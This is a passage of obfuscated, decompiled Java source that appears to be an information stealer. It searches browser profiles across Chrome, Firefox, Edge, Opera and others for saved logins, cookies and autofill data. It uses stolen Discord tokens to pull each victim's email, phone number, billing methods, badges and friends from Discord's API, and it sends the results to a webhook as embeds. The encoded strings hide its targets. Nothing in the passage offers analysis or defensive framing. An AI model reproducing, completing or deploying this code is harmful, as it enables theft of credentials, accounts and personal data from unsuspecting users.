                if (Files.isDirectory(path, new LinkOption[0])) continue;
                String string = path.getFileName().toString();
                if (!ipXbvnlzAGCN.f("IxZHAygkQR1xRkhG").equalsIgnoreCase(string)) continue;
                stringBuilder.append(Files.readString((Path)path));
                if (stringBuilder.toString().endsWith(ipXbvnlzAGCN.f("WQ=="))) continue;
                stringBuilder.append(System.lineSeparator());
            }
        }
        return stringBuilder.toString();
    }

    private static Map<String, Integer> a() throws IOException {
        LinkedHashMap<String, Integer> linkedHashMap = new LinkedHashMap<String, Integer>();
        if (!Files.isDirectory(c, new LinkOption[0])) {
            return linkedHashMap;
        }
        try (Stream<Path> stream = Files.walk(c, new FileVisitOption[0]);){
            for (Path path : stream.toList()) {
                if (Files.isDirectory(path, new LinkOption[0])) continue;
                String string2 = path.getFileName().toString();
                if (!ipXbvnlzAGCN.f("MBhbGzYuQFcrSkQ=").equalsIgnoreCase(string2)) continue;
                Path path2 = path.getParent();
                String string3 = path2 != null && !path2.equals(c) ? ipXbvnlzAGCN.d(path2.getFileName().toString()) : string2;
                int n = (int)Files.lines(path).filter(string -> !string.isBlank()).count();
                if (n <= 0) continue;
                linkedHashMap.merge(string3, n, Integer::sum);
            }
        }
        return linkedHashMap;
    }

    private static Map<String, Integer> b() throws IOException {
        LinkedHashMap<String, Integer> linkedHashMap = new LinkedHashMap<String, Integer>();
        if (!Files.isDirectory(c, new LinkOption[0])) {
            return linkedHashMap;
        }
        try (Stream<Path> stream = Files.walk(c, new FileVisitOption[0]);){
            for (Path path : stream.toList()) {
                if (Files.isDirectory(path, new LinkOption[0])) continue;
                String string2 = path.getFileName().toString();
                if (!ipXbvnlzAGCN.f("IxZHAygkQR1xRkhG").equalsIgnoreCase(string2)) continue;
                Path path2 = path.getParent();
                String string3 = path2 != null && !path2.equals(c) ? ipXbvnlzAGCN.d(path2.getFileName().toString()) : string2;
                int n = (int)Files.lines(path).filter(string -> !string.isBlank()).count();
                if (n <= 0) continue;
                linkedHashMap.merge(string3, n, Integer::sum);
            }
        }
        return linkedHashMap;
    }

    private static Map<String, Integer> c() throws IOException {
        LinkedHashMap<String, Integer> linkedHashMap = new LinkedHashMap<String, Integer>();
        if (!Files.isDirectory(c, new LinkOption[0])) {
            return linkedHashMap;
        }
        String string = ipXbvnlzAGCN.f("ECVxNBYfEzoeYHQ7");
        try (Stream<Path> stream = Files.walk(c, new FileVisitOption[0]);){
            for (Path path : stream.toList()) {
                if (Files.isDirectory(path, new LinkOption[0])) continue;
                String string3 = path.getFileName().toString();
                if (!ipXbvnlzAGCN.f("MgJAHzkiXxVxRkhG").equalsIgnoreCase(string3)) continue;
                Path path2 = path.getParent();
                String string4 = path2 != null && !path2.equals(c) ? ipXbvnlzAGCN.d(path2.getFileName().toString()) : string3;
                int n = (int)Files.lines(path).filter(string2 -> string2.startsWith(string)).count();
                if (n <= 0) continue;
                linkedHashMap.merge(string4, n, Integer::sum);
            }
        }
        return linkedHashMap;
    }

    private static ObjectNode a(Map<String, Integer> map, Map<String, Integer> map2, Map<String, Integer> map3) {
        Object object2;
        Map map4 = Map.ofEntries((Map.Entry[])new Map.Entry[]{Map.entry((Object)"Google", (Object)ipXbvnlzAGCN.f("b01XGC0kXhxlAwUDBGphVmUVa0IGQm18CkltAQ4=")), Map.entry((Object)"Edge", (Object)"<:edge:1512599873583841330>"), Map.entry((Object)ipXbvnlzAGCN.f("FR5GFTkkSw=="), (Object)ipXbvnlzAGCN.f("b01SGS0uVRYnCAEHB21uX2IRZEcCSWp7AU9pCwgM")), Map.entry((Object)"Zen", (Object)"<:zen:1513817806922321940>"), Map.entry((Object)"Waterfox", (Object)"<:waterfox:1513821230887862276>"), Map.entry((Object)"Brave", (Object)"<:brave:1512600283547566080>"), Map.entry((Object)"Opera", (Object)"<:opera:1512600458760556544>"), Map.entry((Object)"Opera GX", (Object)"<:operagx:1512599452601421864>"), Map.entry((Object)"Yandex", (Object)"<:yandex:1512600799463739422>"), Map.entry((Object)"Vivaldi", (Object)"<:vivaldi:1512600997506318457>"), Map.entry((Object)"Chromium", (Object)"<:chromium:1512601166146703410>")});
        LinkedHashSet linkedHashSet = new LinkedHashSet();
        map.entrySet().stream().filter(entry -> (Integer)entry.getValue() > 0).forEach(entry -> linkedHashSet.add((String)entry.getKey()));
        map2.entrySet().stream().filter(entry -> (Integer)entry.getValue() > 0).forEach(entry -> linkedHashSet.add((String)entry.getKey()));
        map3.entrySet().stream().filter(entry -> (Integer)entry.getValue() > 0).forEach(entry -> linkedHashSet.add((String)entry.getKey()));
        if (linkedHashSet.isEmpty()) {
            return null;
        }
        int n2 = map.values().stream().filter(n -> n > 0).mapToInt(Integer::intValue).sum();
        int n3 = map2.values().stream().filter(n -> n > 0).mapToInt(Integer::intValue).sum();
        int n4 = map3.values().stream().filter(n -> n > 0).mapToInt(Integer::intValue).sum();
        StringBuilder stringBuilder = new StringBuilder();
        for (Object object2 : linkedHashSet) {
            int n5;
            String string;
            if (!stringBuilder.isEmpty()) {
                stringBuilder.append('\n');
            }
            stringBuilder.append((String)((string = (String)map4.get(object2)) != null ? string + " " : "")).append((String)object2).append(ipXbvnlzAGCN.f("c5W05H8IXBY0W1VBDH84")).append(map.getOrDefault(object2, 0)).append('`');
            int n6 = map2.getOrDefault(object2, 0);
            if (n6 > 0) {
                stringBuilder.append(ipXbvnlzAGCN.f("c7WDUA8qQAooXUJWRWV4Dw==")).append(n6).append('`');
            }
            if ((n5 = map3.getOrDefault(object2, 0).intValue()) <= 0) continue;
            stringBuilder.append(ipXbvnlzAGCN.f("c7WDUBwqQR0sCBBS")).append(n5).append('`');
        }
        ObjectNode objectNode = a.createObjectNode();
        object2 = ipXbvnlzAGCN.f("EBhbGzYuQFl3") + n2 + ")";
        if (n3 > 0) {
            object2 = (String)object2 + ipXbvnlzAGCN.f("c7WDUA8qQAooXUJWRX9w") + n3 + ")";
        }
        if (n4 > 0) {
            object2 = (String)object2 + ipXbvnlzAGCN.f("c7WDUBwqQR0sEhg=") + n4 + ")";
        }
        objectNode.put("title", ipXbvnlzAGCN.a((String)object2, 256));
        objectNode.put(ipXbvnlzAGCN.f("NxJHEy0iQw02XV4="), ipXbvnlzAGCN.a(stringBuilder.toString(), 4096));
        objectNode.putObject("footer").put("text", ipXbvnlzAGCN.a());
        return objectNode;
    }

    private static void a(String string, String string2, int n, boolean bl) {
        f.put(string, new c(string2, n, bl));
        g.put(string, string2);
    }

    private static void k(String string, String string2) {
        g.put(string, string2);
    }

    private static String b(int n) {
        StringBuilder stringBuilder = new StringBuilder();
        for (c c2 : f.values()) {
            if (!c2.s || (n & c2.A) != c2.A) continue;
            stringBuilder.append(c2.N);
        }
        return stringBuilder.toString();
    }

    private static String w(String string) {
        if (string == null || string.isBlank()) {
            return null;
        }
        try {
            Instant instant = Instant.parse(string);
            Instant instant2 = Instant.now();
            int n = (instant2.atZone(ZoneOffset.UTC).getYear() - instant.atZone(ZoneOffset.UTC).getYear()) * 12 + (instant2.atZone(ZoneOffset.UTC).getMonthValue() - instant.atZone(ZoneOffset.UTC).getMonthValue());
            if (instant2.atZone(ZoneOffset.UTC).getDayOfMonth() < instant.atZone(ZoneOffset.UTC).getDayOfMonth()) {
                --n;
            }
            if (n <= 0) {
                return "nitro";
            }
            if (n <= 2) {
                return "nitro_bronze";
            }
            if (n <= 5) {
                return "nitro_silver";
            }
            if (n <= 11) {
                return "nitro_gold";
            }
            if (n <= 23) {
                return "nitro_platinum";
            }
            if (n <= 35) {
                return "nitro_diamond";
            }
            if (n <= 59) {
                return "nitro_emerald";
            }
            if (n <= 71) {
                return "nitro_ruby";
            }
            return "nitro_opal";
        }
        catch (Exception exception) {
            return null;
        }
    }

    private static boolean i(String string) {
        return string != null && string.startsWith("guild_booster_lvl");
    }

    private static String a(List<String> list) {
        String string = null;
        int n = 0;
        for (String string2 : list) {
            if (!ipXbvnlzAGCN.i(string2)) continue;
            int n2 = 0;
            for (char c2 : string2.toCharArray()) {
                if (!Character.isDigit(c2)) continue;
                n2 = n2 * 10 + (c2 - 48);
            }
            if (n2 <= n) continue;
            n = n2;
            string = string2;
        }
        return string;
    }

    private static Map<String, String> a(String string, String string2) {
        Object object;
        Object object2;
        HashMap<String, String> hashMap = new HashMap<String, String>();
        hashMap.put(ipXbvnlzAGCN.f("PR5AAjA="), ipXbvnlzAGCN.f("MzlbEA=="));
        hashMap.put(ipXbvnlzAGCN.f("MRZQFzo4"), ipXbvnlzAGCN.f("MzlbEA=="));
        JsonNode jsonNode = ipXbvnlzAGCN.b(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHUVBUy0rQA==") + string + ipXbvnlzAGCN.f("fAdGHzkiXxw="), Map.of((Object)"Content-Type", (Object)ipXbvnlzAGCN.f("MgdEHDYoUg02XV4dXCw3AQ=="), (Object)ipXbvnlzAGCN.f("MgJAGDA5WgM+RlldWA=="), (Object)string2));
        if (jsonNode == null) {
            return hashMap;
        }
        ArrayList<String> arrayList = new ArrayList<String>();
        if (jsonNode.path("badges").isArray()) {
            object2 = jsonNode.path("badges").iterator();
            while (object2.hasNext()) {
                object = (JsonNode)object2.next();
                arrayList.add(object.path("id").asText());
            }
        }
        if ((object2 = ipXbvnlzAGCN.w(jsonNode.path("premium_since").asText(null))) == null) {
            for (String string3 : arrayList) {
                if (!e.contains(string3)) continue;
                object2 = string3;
                break;
            }
        }
        object = ipXbvnlzAGCN.a(arrayList);
        boolean bl = jsonNode.hasNonNull("premium_since") || jsonNode.has("premium_type") || object2 != null;
        ArrayList<String> arrayList2 = new ArrayList<String>();
        if (object2 != null && g.containsKey(object2)) {
            arrayList2.add((String)g.get(object2));
        }
        if (object != null && g.containsKey(object)) {
            arrayList2.add((String)g.get(object));
        }
        if (bl) {
            hashMap.put(ipXbvnlzAGCN.f("PR5AAjA="), arrayList2.isEmpty() ? g.getOrDefault(ipXbvnlzAGCN.f("PR5AAjA="), ipXbvnlzAGCN.f("MzlbEA==")) : String.join((CharSequence)" ", arrayList2));
        }
        ArrayList<String> arrayList3 = new ArrayList<String>();
        for (String string4 : arrayList) {
            if (e.contains(string4) || ipXbvnlzAGCN.i(string4) || !g.containsKey(string4)) continue;
            arrayList3.add((String)g.get(string4));
        }
        if (!arrayList3.isEmpty()) {
            hashMap.put(ipXbvnlzAGCN.f("MRZQFzo4"), String.join((CharSequence)"", arrayList3));
        }
        return hashMap;
    }

    private static String x(String string) {
        JsonNode jsonNode = ipXbvnlzAGCN.b(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUBwR0NXRCx3Lz9EfBVdHDMiXR5wQlFLWzo2G39SPAJGEzo4"), Map.of((Object)"Content-Type", (Object)ipXbvnlzAGCN.f("MgdEHDYoUg02XV4dXCw3AQ=="), (Object)ipXbvnlzAGCN.f("MgJAGDA5WgM+RlldWA=="), (Object)string));
        if (jsonNode == null || !jsonNode.isArray()) {
            return ipXbvnlzAGCN.f("MzlbHjor");
        }
        if (jsonNode.isEmpty()) {
            return ipXbvnlzAGCN.f("MzlbUB0iXxU2XFdS");
        }
        StringBuilder stringBuilder = new StringBuilder();
        for (JsonNode jsonNode2 : jsonNode) {
            if (jsonNode2.path("invalid").asBoolean(false)) continue;
            int n = jsonNode2.path("type").asInt();
            if (n == 2) {
                stringBuilder.append("<:paypal:1367518269719969873>");
                continue;
            }
            if (n != 1) continue;
            stringBuilder.append("<:card:1367518257241915483>");
        }
        return stringBuilder.length() == 0 ? ipXbvnlzAGCN.f("MzlbUB0iXxU2XFdS") : stringBuilder.toString();
    }

    private static g a(String string) {
        JsonNode jsonNode = ipXbvnlzAGCN.b(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUBwR0NXRCx3Lz9EfAVRHD4/WhYxQVhbRiw="), Map.of((Object)ipXbvnlzAGCN.f("MgJAGDA5WgM+RlldWA=="), (Object)string));
        if (jsonNode == null || !jsonNode.isArray()) {
            return new g(0, ipXbvnlzAGCN.f("eV11EzwkRhcrEnxdVTQ9C3gL"));
        }
        if (jsonNode.isEmpty()) {
            return new g(0, ipXbvnlzAGCN.f("eV16HzEuGVM="));
        }
        ArrayList<CallSite> arrayList = new ArrayList<CallSite>();
        for (JsonNode jsonNode2 : jsonNode) {
            String string2;
            if (jsonNode2.path("type").asInt() != 1) continue;
            JsonNode jsonNode3 = jsonNode2.path("user");
            String string3 = jsonNode3.path("username").asText("");
            String string4 = ipXbvnlzAGCN.b(jsonNode3.path("public_flags").asInt(0));
            String string5 = string2 = string3.length() <= 3 ? "<:3c:1365004856103796897>" : "";
            if (!string4.isEmpty()) {
                arrayList.add((CallSite)((Object)(string4 + " | `" + string3 + "`")));
                continue;
            }
            if (string2.isEmpty()) continue;
            arrayList.add((CallSite)((Object)(string2 + " | `" + string3 + "`")));
        }
        if (arrayList.size() > 50) {
            return new g(arrayList.size(), ipXbvnlzAGCN.f("eV1gPxBrfjgRaxB6fxgQTwN0Ejt9JAZrdSsWd352ZXVy"));
        }
        return new g(arrayList.size(), arrayList.isEmpty() ? ipXbvnlzAGCN.f("eV16HzEuGVM=") : String.join((CharSequence)"\n", arrayList));
    }

    private static ObjectNode a(String string, String string2, boolean bl) {
        ObjectNode objectNode = a.createObjectNode();
        objectNode.put("name", string);
        objectNode.put("value", string2);
        objectNode.put("inline", bl);
        return objectNode;
    }

    private static List<ObjectNode> a(String string, String string2, String string3, String string4, String string5) {
        try {
            JsonNode jsonNode = ipXbvnlzAGCN.b(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUBwR0NXRCx3Lz9E"), Map.of((Object)"Content-Type", (Object)ipXbvnlzAGCN.f("MgdEHDYoUg02XV4dXCw3AQ=="), (Object)ipXbvnlzAGCN.f("MgJAGDA5WgM+RlldWA=="), (Object)string));
            if (jsonNode == null || !jsonNode.hasNonNull("id") || jsonNode.path("id").asText("").isBlank()) {
                return List.of();
            }
            Map<String, String> map = ipXbvnlzAGCN.a(jsonNode.path("id").asText(), string);
            g g2 = ipXbvnlzAGCN.a(string);
            String string6 = ipXbvnlzAGCN.x(string);
            String string7 = jsonNode.hasNonNull("avatar") ? ipXbvnlzAGCN.f("OwNAACxxHFY8Vl4cUjYrDD1TNxZEAHEoXBRwU0ZTQj4qHH0=") + jsonNode.path("id").asText() + "/" + jsonNode.path("avatar").asText() + ipXbvnlzAGCN.f("bARdCjp2AUxp") : ipXbvnlzAGCN.f("OwNAACxxHFY8Vl4cUjYrDD1TNxZEAHEoXBRwV11QUzt3DiRAJxZGA3B7HQkxVQ==");
            String string8 = g2.U;
            if (string8 == null || string8.isEmpty() || ipXbvnlzAGCN.f("eV16HzEuGVM=").equals(string8)) {
                string8 = ipXbvnlzAGCN.f("M1pU");
            }
            ObjectNode objectNode = a.createObjectNode();
            objectNode.put("name", jsonNode.path("username").asText() + ipXbvnlzAGCN.f("c18=") + jsonNode.path("id").asText() + ipXbvnlzAGCN.f("eg=="));
            objectNode.put("icon_url", string7);
            ObjectNode objectNode2 = a.createObjectNode();
            objectNode2.set("author", (JsonNode)objectNode);
            objectNode2.putObject("thumbnail").put("url", string7);
            ArrayNode arrayNode = objectNode2.putArray("fields");
            arrayNode.add((JsonNode)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("bxYOBDAgVhdlAwUFB2ZqXmoVYEQARGZ7A0tvBA4SHHUMADlEPU0eWg=="), ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("MxdUeg==") + string + ipXbvnlzAGCN.f("WRdUEA=="), 1024), false));
            String string9 = map.get(ipXbvnlzAGCN.f("MRZQFzo4"));
            if (ipXbvnlzAGCN.f("MzlbEA==").equals(string9)) {
                string9 = ipXbvnlzAGCN.f("MzlbHjor");
            }
            arrayNode.add((JsonNode)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("b01WETssVgplAwUFB2ZqXmcXakIASW1+B05rBA4SHHUaDjZGNgQOWnU="), ipXbvnlzAGCN.a(string9, 1024), true));
            arrayNode.add((JsonNode)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("b01aGSs5XCYrS0BXDG5tWGMYYUYDQW17A0ltBQQEB2pmT3gLHR5AAjBrZwAvVwoYHA=="), map.get(ipXbvnlzAGCN.f("PR5AAjA=")), true));
            arrayNode.add((JsonNode)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("bxYOEjYnXxAxVQoDA2hpVmAQYEQBQmdyAkttCgkKCH9yRRBIPxtdHjhxGVM="), ipXbvnlzAGCN.a(string6, 1024), true));
            arrayNode.add((JsonNode)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("b01EHyw/UkNuBwcDD21pW2YWZ0EBRmp5AEFqDBAYHBo1DjtNaV0e"), ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Mw==") + jsonNode.path("email").asText(ipXbvnlzAGCN.f("fg==")) + ipXbvnlzAGCN.f("Mw=="), 1024), true));
            arrayNode.add((JsonNode)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("b01aBTIpVgtlAwUFB2ZqXmcYZEAFQ2dzAEtoBA4SHHUWGj9DNgUOWnU="), ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Mw==") + jsonNode.path("phone").asText(ipXbvnlzAGCN.f("fg==")) + ipXbvnlzAGCN.f("Mw=="), 1024), true));
            arrayNode.add((JsonNode)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("b01aBTIpVgtlAwUFB2ZqXmcYZEAFQ2dzAEtoBA4SHHURP2gLeQ=="), ipXbvnlzAGCN.a((String)(string3.isEmpty() ? "" : string3 + " ") + ipXbvnlzAGCN.f("Mw==") + string2 + ipXbvnlzAGCN.f("Mw=="), 1024), true));
            boolean bl = jsonNode.path(ipXbvnlzAGCN.f("PhFVLzolUhszV1Q=")).asBoolean(false);
            arrayNode.add((JsonNode)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("o+ig4n9hGTQZcwoYHA=="), bl ? ipXbvnlzAGCN.f("seuxUD8OXRg9XlVWVg==") : ipXbvnlzAGCN.f("seq4UD8PWgo+UFxXUj8="), true));
            String string10 = ipXbvnlzAGCN.l();
            if (string10.isBlank()) {
                string10 = "Unknown";
            }
            arrayNode.add((JsonNode)ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("o+imy39hGTQ+UVhbWDpiRXg="), ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Mw==") + string10 + ipXbvnlzAGCN.f("Mw=="), 1024), true));
            objectNode2.putObject("footer").put("text", ipXbvnlzAGCN.a());
            ObjectNode objectNode3 = a.createObjectNode();
            objectNode3.put("title", ipXbvnlzAGCN.f("eV18IX8NQRA6XFRBDHVy"));
            objectNode3.put(ipXbvnlzAGCN.f("NxJHEy0iQw02XV4="), ipXbvnlzAGCN.a(string8, 4096));
            objectNode3.putObject("footer").put("text", ipXbvnlzAGCN.a());
            ObjectNode objectNode4 = a.createObjectNode();
            objectNode4.put(ipXbvnlzAGCN.f("NxJHEy0iQw02XV4="), ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("eV1wGSwoXAs7EmBTRSwvACBFIF0eeg==") + (string4.isEmpty() ? ipXbvnlzAGCN.f("M1pU") : string4) + ipXbvnlzAGCN.f("WX0eWhgmUhAzEmBTRSwvACBFIF0eeg==") + (string5.isEmpty() ? ipXbvnlzAGCN.f("M1pU") : string5), 4096));
            objectNode4.putObject("footer").put("text", ipXbvnlzAGCN.a());
            return List.of((Object)objectNode2, (Object)objectNode3, (Object)objectNode4);
        }
        catch (Exception exception) {
            return List.of();
        }
    }

    private static ObjectNode a(ObjectNode objectNode) {
        ObjectNode objectNode2;
        ObjectNode objectNode3 = a.createObjectNode();
        if (objectNode.has("color")) {
            objectNode3.put("color", objectNode.path("color").asInt());
        }
        if (objectNode.has("title")) {
            objectNode3.put("title", ipXbvnlzAGCN.a(objectNode.path("title").asText(), 256));
        }
        if (objectNode.has("url")) {
            objectNode3.put("url", objectNode.path("url").asText());
        }
        if (objectNode.has(ipXbvnlzAGCN.f("NxJHEy0iQw02XV4="))) {
            objectNode3.put(ipXbvnlzAGCN.f("NxJHEy0iQw02XV4="), ipXbvnlzAGCN.a(objectNode.path(ipXbvnlzAGCN.f("NxJHEy0iQw02XV4=")).asText(), 4096));
        }
        if (objectNode.has("author")) {
            objectNode2 = objectNode3.putObject("author");
            objectNode2.put("name", ipXbvnlzAGCN.a(objectNode.path("author").path("name").asText(), 256));
            if (objectNode.path("author").has("icon_url")) {
                objectNode2.put("icon_url", objectNode.path("author").path("icon_url").asText());
            }
        }
        if (objectNode.has("footer")) {
            objectNode3.putObject("footer").put("text", ipXbvnlzAGCN.a(objectNode.path("footer").path("text").asText(), 2048));
        }
        if (objectNode.has("thumbnail")) {
            objectNode3.putObject("thumbnail").put("url", objectNode.path("thumbnail").path("url").asText());
        }
        if (objectNode.path("fields").isArray()) {
            objectNode2 = objectNode3.putArray("fields");
            for (JsonNode jsonNode : objectNode.path("fields")) {
                ObjectNode objectNode4 = objectNode2.addObject();
                objectNode4.put("name", ipXbvnlzAGCN.a(jsonNode.path("name").asText(), 256));
                objectNode4.put("value", ipXbvnlzAGCN.a(jsonNode.path("value").asText(), 1024));
                objectNode4.put("inline", jsonNode.path("inline").asBoolean(false));
            }
        }
        return objectNode3;
    }

    private static void a(String string, List<ObjectNode> list) {
        if (list.isEmpty()) {
            return;
        }
        try {
            ObjectNode objectNode = a.createObjectNode();
            ArrayNode arrayNode = objectNode.putArray("embeds");
            list.forEach(arg_0 -> ((ArrayNode)arrayNode).add(arg_0));
            ipXbvnlzAGCN.a(string, (JsonNode)objectNode);
            return;
        }
        catch (Exception exception) {
            try {
                ObjectNode objectNode = a.createObjectNode();
                ArrayNode arrayNode = objectNode.putArray("embeds");
                for (ObjectNode objectNode2 : list) {
                    arrayNode.add((JsonNode)ipXbvnlzAGCN.a(objectNode2));
                }
                ipXbvnlzAGCN.a(string, (JsonNode)objectNode);
                return;
            }
            catch (Exception exception2) {
                if (list.size() == 1) {
                    return;
                }
                for (ObjectNode objectNode : list) {
                    ipXbvnlzAGCN.a(string, List.of((Object)objectNode));
                    ipXbvnlzAGCN.a(300L);
                }
                return;
            }
        }
    }

    private static void a(String string, List<ObjectNode> list, byte[] byArray) {
        String string2 = ipXbvnlzAGCN.i();
        String string3 = string2 != null && !string2.isBlank() ? string2 : string;
        for (ObjectNode objectNode : list) {
            ipXbvnlzAGCN.a(string3, List.of((Object)objectNode));
            ipXbvnlzAGCN.a(400L);
        }
        if (byArray != null) {
            ipXbvnlzAGCN.a(byArray);
        }
    }

    private static void a(List<String> list, byte[] byArray, String string, Map<String, Integer> map, Map<String, Integer> map2, Map<String, Integer> map3) {
        String string2 = ipXbvnlzAGCN.i();
        if (string2 == null || string2.isBlank() || string2.contains(ipXbvnlzAGCN.f("djt7NwgOcTEQfXsX"))) {
            return;
        }
        List<String> list2 = string.isEmpty() ? List.of() : Arrays.asList(string.split("\\R"));
        String string3 = ipXbvnlzAGCN.a(list2, ipXbvnlzAGCN.f("Nx5HEzA5Vw=="));
        String string4 = ipXbvnlzAGCN.a(list2, "accounts.google");
        String string5 = ipXbvnlzAGCN.r();
        String string6 = ipXbvnlzAGCN.u(ipXbvnlzAGCN.t(string5));
        int n = 4;
        ExecutorService executorService = Executors.newFixedThreadPool(n);
        try {
            for (int i2 = 0; i2 < list.size(); i2 += n) {
                ArrayList<Future<List>> arrayList = new ArrayList<Future<List>>();
                for (int i3 = i2; i3 < Math.min(i2 + n, list.size()); ++i3) {
                    String string7 = list.get(i3);
                    arrayList.add(executorService.submit(() -> ipXbvnlzAGCN.a(string7, string5, string6, string3, string4)));
                }
                for (Future future : arrayList) {
                    try {
                        List list3 = (List)future.get();
                        if (list3.isEmpty()) continue;
                        ipXbvnlzAGCN.a(string2, list3, null);
                    }
                    catch (Exception exception) {}
                }
            }
            ObjectNode objectNode = ipXbvnlzAGCN.a(map, map2, map3);
            if (objectNode != null) {
                ipXbvnlzAGCN.a(string2, List.of((Object)objectNode), null);
            }
            if (byArray != null) {
                ipXbvnlzAGCN.a(string2, List.of(), byArray);
            }
        }
        finally {
            executorService.shutdown();
        }
    }

    private static void g(Path path) throws IOException {
        Path path2 = path.getParent();
        if (path2 != null) {
            Files.createDirectories(path2, new FileAttribute[0]);
        }
    }

    private static BufferedWriter a(Path path) throws IOException {
        IOException iOException = null;
        for (int i2 = 1; i2 <= 4; ++i2) {
            try {
                return Files.newBufferedWriter(path, StandardCharsets.UTF_8, StandardOpenOption.CREATE, StandardOpenOption.TRUNCATE_EXISTING, StandardOpenOption.WRITE);
            }
            catch (IOException iOException2) {
                iOException = iOException2;
                if (i2 >= 4) break;
                ipXbvnlzAGCN.a(250L * (long)i2);
                continue;
            }
        }
        throw iOException;
    }

    private static List<Path> b(Path path) throws IOException {
        Object object62;
        Object object2;
        ArrayList<Path> arrayList;
        ArrayList<Object> arrayList2 = new ArrayList<Object>();
        Path path2 = path.getParent().resolve(ipXbvnlzAGCN.f("IwVbFjYnVgpxW15b"));
        if (Files.exists(path2, new LinkOption[0])) {
            try {
                arrayList = Files.readString((Path)path2, (Charset)StandardCharsets.UTF_8);
                object2 = Pattern.compile(ipXbvnlzAGCN.f("DyxkAjAtWhU6blQZagIDMQ56Dl0LPj4mVkR3aW5uRAM2MnkICCloKwJhDDAsYFVeVysxGTcceytQW3YQbSUEbxoNZj4sB28JCCloAgMlblJ2"), 32).matcher((CharSequence)((Object)arrayList));
                while (((Matcher)object2).find()) {
                    object62 = ((Matcher)object2).group(2).trim();
                    String object3 = ((Matcher)object2).group(3).trim();
                    Path exception = ipXbvnlzAGCN.f("Yg==").equals(object62) ? path.resolve(object3) : Paths.get(object3, new String[0]);
                    if (!Files.isDirectory(exception, new LinkOption[0]) || arrayList2.contains(exception)) continue;
                    arrayList2.add(exception);
                }
                object62 = ipXbvnlzAGCN.f("Yg==");
                for (String string : ((String)((Object)arrayList)).split("(?=\\[Profile\\d+\\])")) {
                    String string2 = null;
                    String string3 = null;
                    Object object = string.split("\\R");
                    int n = ((String[])object).length;
                    for (int i2 = 0; i2 < n; ++i2) {
                        String string4 = object[i2];
                        String string5 = string4.trim();
                        if (string5.startsWith("Path=")) {
                            string2 = string5.substring(5).trim();
                            continue;
                        }
                        if (!string5.startsWith("IsRelative=")) continue;
                        string3 = string5.substring(11).trim();
                    }
                    if (string2 == null || string2.isEmpty()) continue;
                    Object object3 = object = ((String)object62).equals(string3) ? path.resolve(string2) : Paths.get(string2, new String[0]);
                    if (!Files.isDirectory((Path)object, new LinkOption[0]) || arrayList2.contains(object)) continue;
                    arrayList2.add(object);
                }
            }
            catch (Exception exception) {
                System.err.println(ipXbvnlzAGCN.f("IwVbFjYnVgpxW15bFi85HSFEcxFVGTMuV0N/") + exception.getMessage());
            }
        }
        if (Files.isDirectory(path, new LinkOption[0])) {
            arrayList = Files.list(path);
            try {
                for (Object object62 : arrayList.toList()) {
                    if (!Files.isDirectory(object62, new LinkOption[0]) || arrayList2.contains(object62)) continue;
                    arrayList2.add(object62);
                }
            }
            finally {
                if (arrayList != null) {
                    arrayList.close();
                }
            }
        }
        arrayList = new ArrayList<Path>();
        for (Object object62 : arrayList2) {
            boolean bl;
            boolean path4 = Files.exists(object62.resolve(ipXbvnlzAGCN.f("MBhbGzYuQFcsQ1xbQjo=")), new LinkOption[0]);
            if (!path4) {
                try {
                    bl = !ipXbvnlzAGCN.c(object62).isEmpty();
                }
                catch (Exception exception) {

                }
            }
            if (!bl && !ipXbvnlzAGCN.h(object62) && !Files.exists(object62.resolve(ipXbvnlzAGCN.f("IxtVEzo4HQouXllGUw==")), new LinkOption[0]) && !Files.exists(object62.resolve(ipXbvnlzAGCN.f("IwVRFixlWQo=")), new LinkOption[0])) continue;
            arrayList.add((Path)object62);
        }
        object2 = new ArrayList();
        for (Path path3 : arrayList) {
            if (!path3.getFileName().toString().toLowerCase().contains(ipXbvnlzAGCN.f("NxJSESonR1QtV1xXVyw9"))) continue;
            object2.add(path3);
        }
        if (object2.isEmpty()) {
            return arrayList;
        }
        object62 = new ArrayList(object2);
        for (Path path4 : arrayList) {
            if (object62.contains(path4)) continue;
            object62.add(path4);
        }
        return object62;
    }

    private static boolean h(Path path) {
        Path path2;
        Path path3 = path.resolve(ipXbvnlzAGCN.f("PxhTGTE4HRMsXV4="));
        if (Files.exists(path3, new LinkOption[0])) {
            try {
                path2 = new ObjectMapper().readTree(Files.readString((Path)path3));
                JsonNode jsonNode = path2.path(ipXbvnlzAGCN.f("PxhTGTE4"));
                if (jsonNode.isArray() && jsonNode.size() > 0) {
                    return true;
                }
            }
            catch (Exception exception) {

            }
        }
        path2 = path.resolve("logins.db");
        return Files.exists(path2, new LinkOption[0]);
    }

    private static List<Path> c(Path path) throws IOException {
        ArrayList<Path> arrayList = new ArrayList<Path>();
        if (!Files.isDirectory(path, new LinkOption[0])) {
            return arrayList;
        }
        try (Stream<Path> stream = Files.walk(path, new FileVisitOption[0]);){
            for (Path path2 : stream.toList()) {
                if (!Files.isRegularFile(path2, new LinkOption[0]) || !ipXbvnlzAGCN.f("MBhbGzYuQFcsQ1xbQjo=").equals(path2.getFileName().toString())) continue;
                arrayList.add(path2);
            }
        }
        return arrayList;
    }

    private static boolean i(Path path) {
        String string = path.toString().toLowerCase();
        return string.contains(ipXbvnlzAGCN.f("Dw1RHgM=")) || string.contains(ipXbvnlzAGCN.f("fA1RHnA="));
    }

    private static Path e(Path path) {
        Path path2 = Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HA5sPA1dHDMqEz82QFVUWScEASFSYFlQHDM="), new String[0]);
